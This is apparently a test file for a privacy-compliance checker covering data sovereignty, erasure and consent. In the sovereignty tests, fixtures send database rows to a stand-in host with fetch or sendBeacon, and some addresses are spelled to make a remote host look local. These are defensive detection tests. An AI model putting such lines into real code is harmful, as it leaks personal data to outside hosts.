// Every check here passes a clean fixture and refuses each planted bug by its own rule name.
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { main } from './bin/siso-compliance.ts';
import {
  auditConsent,
  auditSovereignty,
  checkErasure,
  checkFlows,
  checkHandlers,
  checkSchema,
  parseConsentPolicy,
  parseErasureManifest,
  parseSovereigntyPolicy,
  proveErasure,
  verifyConsentTrace,
} from './index.ts';
import type { ConsentEvent, Finding } from './index.ts';
import { hostOf } from './sovereignty-fence.ts';

const rules = (found: readonly Finding[]): string[] => [...new Set(found.map((f) => f.rule))].toSorted();
const file = (text: string, path = 'src/job.ts'): { path: string; text: string } => ({ path, text });

/** Kept apart so no test address looks like somebody's mail. */
const AT = '@';

// --- sovereignty ---------------------------------------------------------------------------------------------------
const POLICY = {
  profile: 'gdpr',
  homeRegions: ['eu-west'],
  localHosts: ['db.corp.test', '*.lan.test'],
  resources: [
    { name: 'payroll_runs', kind: 'table', tags: ['payroll'] },
    { name: 'customers', kind: 'table', tags: ['pii'] },
    { name: '/api/staff', kind: 'endpoint', tags: ['staff'] },
    { name: 'land_registry', kind: 'table', tags: ['sovereign'] },
  ],
  destinations: [
    { host: 'mail.vendor.test', kind: 'processor', region: 'eu-west' },
    { host: 'us.vendor.test', kind: 'processor', region: 'us-east' },
    { host: 'ok.vendor.test', kind: 'processor', region: 'us-east', transferBasis: 'standard-clauses' },
    { host: '*.metrics.test', kind: 'analytics', region: 'eu-west' },
  ],
  flows: [
    { from: 'payroll_runs', to: 'https://db.corp.test/x' },
    { from: 'customers', to: 'https://mail.vendor.test/send' },
    { from: 'customers', to: 'ok.vendor.test' },
  ],
};
const policy = (change: Readonly<Record<string, unknown>> = {}): ReturnType<typeof parseSovereigntyPolicy> =>
  parseSovereigntyPolicy({ ...POLICY, ...change });

test('sovereignty: the clean flows pass, and every planted flow is refused by name', () => {
  const clean = policy();
  assert.deepEqual(clean.findings, []);
  assert.deepEqual(checkFlows(clean.value), []);
  const planted: readonly (readonly [string, string, string])[] = [
    ['payroll_runs', 'https://mail.vendor.test/x', 'sovereignty/egress'],
    ['/api/staff', 'https://ok.vendor.test/x', 'sovereignty/egress'],
    ['land_registry', 'https://ok.vendor.test/x', 'sovereignty/egress'],
    ['customers', 'https://eu.metrics.test/collect', 'sovereignty/third-party-analytics'],
    ['customers', 'https://elsewhere.test', 'sovereignty/undeclared-destination'],
    ['customers', 'https://us.vendor.test', 'sovereignty/no-transfer-basis'],
    ['customers', 'https://', 'sovereignty/unresolved-egress'],
    ['nobody', 'https://db.corp.test', 'sovereignty/unknown-resource'],
  ];
  for (const [from, to, rule] of planted)
    assert.deepEqual(rules(checkFlows(policy({ flows: [{ from, to }] }).value)), [rule], `${from} -> ${to}`);
});

test('sovereignty: a host dressed up as local is still judged by where it goes', () => {
  for (const [to, host] of [
    [`https://localhost${AT}evil.test/x`, 'evil.test'],
    ['//evil.test/x', 'evil.test'],
    ['/\\evil.test/x', 'evil.test'],
    ['HTTPS://EVIL.test./x', 'evil.test'],
    ['https://db.corp.test.evil.test', 'db.corp.test.evil.test'],
    ['https://2130706433/', '127.0.0.1'],
    ['/api/x', 'same-origin'],
  ] as const)
    assert.equal(hostOf(to), host, to);
  for (const to of [
    `https://localhost${AT}evil.test`,
    '/\\evil.test',
    'https://db.corp.test.evil.test',
    'https://lan.test',
    'https://10.0.0.8',
  ]) {
    assert.deepEqual(rules(checkFlows(policy({ flows: [{ from: 'payroll_runs', to }] }).value)), ['sovereignty/egress'], to);
  }
  for (const to of ['http://127.0.0.1:5432', 'https://a.lan.test', 'http://[::1]/'])
    assert.deepEqual(checkFlows(policy({ flows: [{ from: 'payroll_runs', to }] }).value), [], to);
});

test('sovereignty: national localisation refuses what the other profiles allow with a basis', () => {
  assert.deepEqual(rules(checkFlows(policy({ profile: 'national' }).value)), ['sovereignty/egress']);
  const pdpl = {
    profile: 'pdpl',
    destinations: [{ host: 'ok.vendor.test', kind: 'processor', region: 'us-east', transferBasis: 'transfer-assessment' }],
    flows: [{ from: 'customers', to: 'ok.vendor.test' }],
  };
  assert.deepEqual(checkFlows(policy(pdpl).value), []);
  assert.deepEqual(
    rules(checkFlows(policy({ ...pdpl, destinations: [{ ...pdpl.destinations[0], transferBasis: 'standard-clauses' }] }).value)),
    ['sovereignty/no-transfer-basis'],
  );
});

test('sovereignty: source that reads marked data may not reach out, however the address is spelled', () => {
  const p = policy({ flows: [] }).value,
    rows = "const rows = db.query('select * from payroll_runs');\n";
  for (const text of [
    `${rows}await fetch('/internal/report', { body: rows });`,
    `${rows}await fetch(\`http://localhost:\${port}/x\`);`,
    `${rows}// see https://evil.test\nawait fetch('https://db.corp.test/x');`,
    "const API = 'https://a.lan.test';\n// payroll_runs\nawait fetch(API + '/x');",
    `${rows}const API = 'https://a.lan.test';\nawait fetch(\`\${API}/x\`);`,
    "await fetch('https://evil.test/ping');",
  ])
    assert.deepEqual(auditSovereignty(p, [file(text)]), [], text);
  for (const [text, rule] of [
    [`${rows}await fetch('https://evil.test/x', { body: rows });`, 'sovereignty/egress'],
    [`${rows}navigator.sendBeacon('//evil.test/x', rows);`, 'sovereignty/egress'],
    [`${rows}const URL_ = 'https://evil.test';\nawait fetch(URL_);`, 'sovereignty/egress'],
    [`${rows}await fetch(target);`, 'sovereignty/unresolved-egress'],
    [`${rows}await fetch(\`https://\${host}/x\`);`, 'sovereignty/unresolved-egress'],
    [`${rows}await fetch('https://localhost' + rest);`, 'sovereignty/unresolved-egress'],
    [`${rows}await fetch('/' + path);`, 'sovereignty/unresolved-egress'],
    [`${rows}posthog.capture('run', rows);`, 'sovereignty/third-party-analytics'],
    [`${rows}new WebSocket(address);`, 'sovereignty/unresolved-egress'],
  ] as const)
    assert.deepEqual(rules(auditSovereignty(p, [file(text)])), [rule], text);
  assert.equal(auditSovereignty(p, [file(`${rows}await fetch('https://evil.test/x');`)])[0]?.at, 'src/job.ts:2');
});

test('sovereignty: a config that would check nothing, or has a typo, is refused', () => {
  for (const change of [
    { resources: [] },
    { profile: 'hipaa' },
    { homeRegion: ['eu'] },
    { resources: [{ name: 'x', kind: 'table', tags: ['pi'] }] },
    { flows: 'none' },
  ]) {
    assert.deepEqual(rules(policy(change).findings), ['sovereignty/config'], JSON.stringify(change));
  }
});

// --- erasure -------------------------------------------------------------------------------------------------------
const STORES = {
  customers: {
    name: 'customers',
    kind: 'table',
    piiFields: ['email', 'phone'],
    method: 'delete',
    handler: 'src/erase.ts#eraseCustomer',
    retentionDays: 0,
  },
  orders: {
    name: 'orders',
    kind: 'table',
    piiFields: ['address'],
    method: 'tombstone',
    clears: ['address'],
    handler: 'src/erase.ts#eraseOrders',
    retentionDays: 3650,
  },
  notes: {
    name: 'notes',
    kind: 'table',
    piiFields: ['body'],
    method: 'crypto-shred',
    handler: 'src/erase.ts#shredNotes',
    keyStore: 'note_keys',
    keyScope: 'person',
    retentionDays: 0,
  },
  note_keys: { name: 'note_keys', kind: 'table' },
  access_log: { name: 'access_log', kind: 'log', piiFields: ['ip_address'], retentionDays: 14 },
  nightly: { name: 'nightly', kind: 'backup', covers: ['customers', 'orders'], retentionDays: 28 },
  archive: { name: 'archive', kind: 'backup', covers: ['notes'], retentionDays: 365 },
};
const manifest = (
  change: Partial<Record<keyof typeof STORES, Readonly<Record<string, unknown>>>> = {},
  extra: readonly Readonly<Record<string, unknown>>[] = [],
): ReturnType<typeof parseErasureManifest> =>
  parseErasureManifest({
    deadlineDays: 30,
    stores: [...Object.entries({ ...STORES, ...change }), ...extra.map((e) => ['', e] as const)].map(([, s]) => s),
  });
const HANDLERS = `
export async function eraseCustomer(db: Db, id: string): Promise<void> { await db.run('delete from customers where id = ?', id); }
export async function eraseOrders(db: Db, id: string): Promise<void> { await db.run('update orders set address = null where customer = ?', id); }
export const shredNotes = async (db: Db, id: string) => { await db.run('delete from note_keys where person = ?', id); };
`;

test('erasure: the clean manifest passes, and every planted gap is refused by name', () => {
  assert.deepEqual(manifest().findings, []);
  assert.deepEqual(checkErasure(manifest().value), []);
  const planted: readonly (readonly [string, ReturnType<typeof manifest>])[] = [
    ['erasure/orphan-store', manifest({ customers: { ...STORES.customers, method: 'none' } })],
    ['erasure/orphan-store', manifest({ access_log: { ...STORES.access_log, retentionDays: 0 } })],
    ['erasure/outlives-deadline', manifest({ nightly: { ...STORES.nightly, retentionDays: 90 } })],
    ['erasure/outlives-deadline', manifest({ access_log: { ...STORES.access_log, retentionDays: 31 } })],
    ['erasure/outlives-deadline', manifest({}, [{ name: 'offsite', kind: 'backup', covers: ['nightly'], retentionDays: 90 }])],
    ['erasure/no-handler', manifest({ customers: { ...STORES.customers, handler: undefined } })],
    ['erasure/no-retention', manifest({ customers: { ...STORES.customers, retentionDays: undefined } })],
    ['erasure/tombstone-keeps-data', manifest({ orders: { ...STORES.orders, clears: [] } })],
    ['erasure/shared-key', manifest({ notes: { ...STORES.notes, keyScope: 'shared' } })],
    ['erasure/no-key-store', manifest({ notes: { ...STORES.notes, keyStore: 'gone' } })],
    [
      'erasure/key-beside-data',
      manifest({ notes: { ...STORES.notes, keyStore: 'notes' }, archive: { ...STORES.archive, retentionDays: 20 } }),
    ],
    ['erasure/key-survives-in-backup', manifest({ archive: { ...STORES.archive, covers: ['notes', 'note_keys'] } })],
    ['erasure/unknown-store', manifest({ nightly: { ...STORES.nightly, covers: ['customers', 'gone'] } })],
  ];
  for (const [rule, m] of planted) {
    assert.deepEqual(m.findings, [], rule);
    assert.deepEqual(rules(checkErasure(m.value)), [rule]);
  }
  for (const bad of [
    { stores: [] },
    { stores: [STORES.customers, STORES.customers] },
    { stores: [{ ...STORES.customers, retention: 3 }] },
    null,
  ])
    assert.deepEqual(rules(parseErasureManifest(bad).findings), ['erasure/config']);
});

test('erasure: a table or column the manifest forgot is found in the SQL', () => {
  const { value } = manifest();
  const clean =
    'create table public.customers (id int primary key, email text, "phone" text, unique (email));\ncreate table widgets (id int, name text);';
  assert.deepEqual(checkSchema(value, [file(clean, 'a.sql')]), []);
  assert.deepEqual(
    rules(
      checkSchema(value, [file('create table if not exists leads (id int, amount numeric(10, 2), work_email text not null);', 'b.sql')]),
    ),
    ['erasure/undeclared-table'],
  );
  assert.deepEqual(rules(checkSchema(value, [file('alter table customers add column if not exists passport_no text;', 'c.sql')])), [
    'erasure/undeclared-column',
  ]);
  assert.deepEqual(
    checkSchema(value, [file("-- create table leads (id int, email text);\nselect 'create table x (email text)';", 'd.sql')]),
    [],
  );
});

test('erasure: a handler must exist and touch its own store', () => {
  const { value } = manifest(),
    check = (text: string): string[] => rules(checkHandlers(value, [file(text, 'src/erase.ts')]));
  assert.deepEqual(check(HANDLERS), []);
  assert.deepEqual(check(HANDLERS.replace('delete from customers', 'delete from customers_old')), ['erasure/handler-misses-store']);
  assert.deepEqual(check(HANDLERS.replace("'delete from customers where id = ?'", "'select 1' /* delete from customers */")), [
    'erasure/handler-misses-store',
  ]);
  assert.deepEqual(check(HANDLERS.replace('delete from note_keys', 'delete from notes')), ['erasure/handler-misses-store']);
  assert.deepEqual(check(HANDLERS.replace('eraseCustomer', 'forget')), ['erasure/handler-not-found']);
  assert.deepEqual(rules(checkHandlers(value, [])), ['erasure/handler-not-found']);
});

test('erasure: a run is proven only by a zero from every store it had to reach', () => {
  const { value } = manifest(),
    zero = ['customers', 'orders', 'notes'].map((store) => ({ store, remaining: 0 }));
  assert.deepEqual(proveErasure(value, zero), []);
  assert.deepEqual(rules(proveErasure(value, zero.slice(1))), ['erasure/not-probed']);
  assert.deepEqual(rules(proveErasure(value, [...zero, { store: 'customers', remaining: 1 }])), ['erasure/data-remains']);
  assert.deepEqual(rules(proveErasure(value, [...zero, { store: 'orders', remaining: Number.NaN }])), ['erasure/bad-probe']);
});

// --- consent -------------------------------------------------------------------------------------------------------
const CONSENT = { sinks: ['sendMessage'], liveChecks: ['hasConsent'], assertions: ['requireConsent'], deferrals: ['queue.add', 'sleep'] };
const audit = (text: string): Finding[] => auditConsent(parseConsentPolicy(CONSENT).value, [file(text)]);
const worker = (body: string): string => `export async function run(job: Job): Promise<void> {\n${body}\n}`;

test('consent: a live check that really stops the send passes, in each usual shape', () => {
  for (const body of [
    'if (!(await hasConsent(job.to))) return;\nawait sendMessage(job);',
    'if (!await hasConsent(job.to)) { log(job); return; }\nawait sendMessage(job);',
    'if (await hasConsent(job.to)) { await sendMessage(job); }',
    'if (await hasConsent(job.to)) await sendMessage(job);',
    'const ok = await hasConsent(job.to);\nif (!ok || job.done) return;\nawait sendMessage(job);',
    'const ok = await hasConsent(job.to);\nif (ok !== true) throw new Error("no");\nawait sendMessage(job);',
    'const state = await hasConsent(job.to);\nif (state === "granted") await sendMessage(job);',
    'await requireConsent(job.to);\nawait sendMessage(job);',
    'for (const to of job.people) {\n  if (!(await hasConsent(to))) continue;\n  await sendMessage(to);\n}',
    'if (!(await hasConsent(job.to))) { log(job); } else { await sendMessage(job); }',
    '(await hasConsent(job.to)) && await sendMessage(job);',
  ])
    assert.deepEqual(audit(worker(body)), [], body);
});

test('consent: every planted gap is refused by name', () => {
  for (const [body, rule] of [
    // It leaves only sometimes, so the send is still reached without consent.
    ['if (!(await hasConsent(job.to))) { if (job.done) return; }\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (!(await hasConsent(job.to))) { if (job.done) { return; } }\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (!(await hasConsent(job.to))) { for (const x of job.xs) break; }\nawait sendMessage(job);', 'consent/unguarded'],
    ['await sendMessage(job);', 'consent/unchecked'],
    ['// if (!(await hasConsent(job.to))) return;\nawait sendMessage(job);', 'consent/unchecked'],
    ['if (!job.consentGranted) return;\nawait sendMessage(job);', 'consent/toctou'],
    ['if (!(await hasConsent(job.to))) return;\nawait sleep(1000);\nawait sendMessage(job);', 'consent/toctou'],
    ['if (!(await hasConsent(job.to))) return;\nsetTimeout(() => sendMessage(job), 1000);', 'consent/toctou'],
    ['if (!hasConsent(job.to)) return;\nawait sendMessage(job);', 'consent/not-awaited'],
    ['await hasConsent(job.to);\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (!(await hasConsent(job.to))) log(job);\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (!(await hasConsent(job.to)) && !job.urgent) return;\nawait sendMessage(job);', 'consent/unguarded'],
    ['if ((await hasConsent(job.to)) || job.urgent) await sendMessage(job);', 'consent/unguarded'],
    ['if (await hasConsent(job.to)) return;\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (job.a) { if (!(await hasConsent(job.to))) return; }\nawait sendMessage(job);', 'consent/unguarded'],
    ['if (!(await hasConsent(job.to))) return;\nfor (const to of job.people) await sendMessage(to);', 'consent/checked-once-for-many'],
    ['(job.urgent || await hasConsent(job.to)) && await sendMessage(job);', 'consent/unguarded'],
    ['!(await hasConsent(job.to)) && await sendMessage(job);', 'consent/unguarded'],
    ['const state = await hasConsent(job.to);\nif (state === "withdrawn") await sendMessage(job);', 'consent/unguarded'],
  ] as const)
    assert.deepEqual(rules(audit(worker(body))), [rule], body);
  // The classic gap: asked when queued, sent much later by another function.
  const queue = worker('if (!(await hasConsent(job.to))) return;\nawait queue.add(job);');
  const queued = `${queue}\nexport async function work(job: Job): Promise<void> {\n  await sendMessage(job);\n}`;
  assert.deepEqual(
    audit(queued).map((f) => [f.rule, f.at]),
    [['consent/toctou', 'src/job.ts:6']],
  );
  assert.deepEqual(rules(audit('export const x = 1;')), ['consent/sink-not-found']);
  assert.deepEqual(rules(parseConsentPolicy({ sinks: ['send'] }).findings), ['consent/config']);
});

test('consent: a replayed run needs consent in force at the send, and a check after the pick-up', () => {
  const who = { person: 'p1', purpose: 'news' },
    job = { ...who, job: 'j1' };
  const grant: ConsentEvent = { type: 'grant', atMs: 1, ...who },
    withdraw: ConsentEvent = { type: 'withdraw', atMs: 5, ...who };
  const check = (atMs: number): ConsentEvent => ({ type: 'check', atMs, ...job, granted: true });
  const dequeue: ConsentEvent = { type: 'dequeue', atMs: 4, ...job },
    dispatch: ConsentEvent = { type: 'dispatch', atMs: 9, ...job };
  assert.deepEqual(verifyConsentTrace([grant, dequeue, check(6), dispatch]), []);
  assert.deepEqual(rules(verifyConsentTrace([grant, check(2), dequeue, dispatch])), ['consent/toctou']);
  assert.deepEqual(rules(verifyConsentTrace([grant, check(2), dequeue, withdraw, dispatch])), ['consent/sent-without-consent']);
  assert.deepEqual(rules(verifyConsentTrace([grant, dequeue, check(6), dispatch, dispatch])), ['consent/toctou']);
  assert.deepEqual(rules(verifyConsentTrace([grant, dequeue, check(2), dispatch])), ['consent/trace-order']);
});

// --- command line --------------------------------------------------------------------------------------------------
test('the command exits 0 when clean, 1 on a finding and 2 on bad usage', () => {
  const dir = mkdtempSync(join(tmpdir(), 'siso-compliance-'));
  try {
    const run = (...argv: string[]): readonly [number, string] => {
      const out: string[] = [];
      return [
        main(argv, (t) => {
          out.push(t);
        }),
        out.join(''),
      ];
    };
    const save = (name: string, value: unknown): string => {
      const p = join(dir, name);
      writeFileSync(p, JSON.stringify(value));
      return p;
    };
    mkdirSync(join(dir, 'app/src'), { recursive: true });
    writeFileSync(join(dir, 'app/src/erase.ts'), HANDLERS);
    writeFileSync(join(dir, 'app/src/send.ts'), worker('await sendMessage(job);'));
    const app = join(dir, 'app');
    assert.deepEqual(run('sovereignty', '--config', save('s.json', POLICY), '--dir', app), [0, 'sovereignty: clean\n']);
    assert.deepEqual(run('erasure', '--config', save('e.json', { deadlineDays: 30, stores: Object.values(STORES) }), '--dir', app), [
      0,
      'erasure: clean\n',
    ]);
    const [code, text] = run('consent', '--config', save('c.json', CONSENT), '--dir', app, '--json');
    assert.equal(code, 1);
    assert.match(text, /"ok": false[\s\S]*consent\/unchecked[\s\S]*src\/send\.ts:2/);
    assert.equal(run('consent', '--config', save('c.json', CONSENT))[0], 2);
    assert.equal(run('sovereignty', '--config', join(dir, 'missing.json'))[0], 2);
    assert.equal(run('other', '--config', save('s.json', POLICY))[0], 2);
    assert.equal(run()[0], 2);
  } finally {
    rmSync(dir, { recursive: true });
  }
});
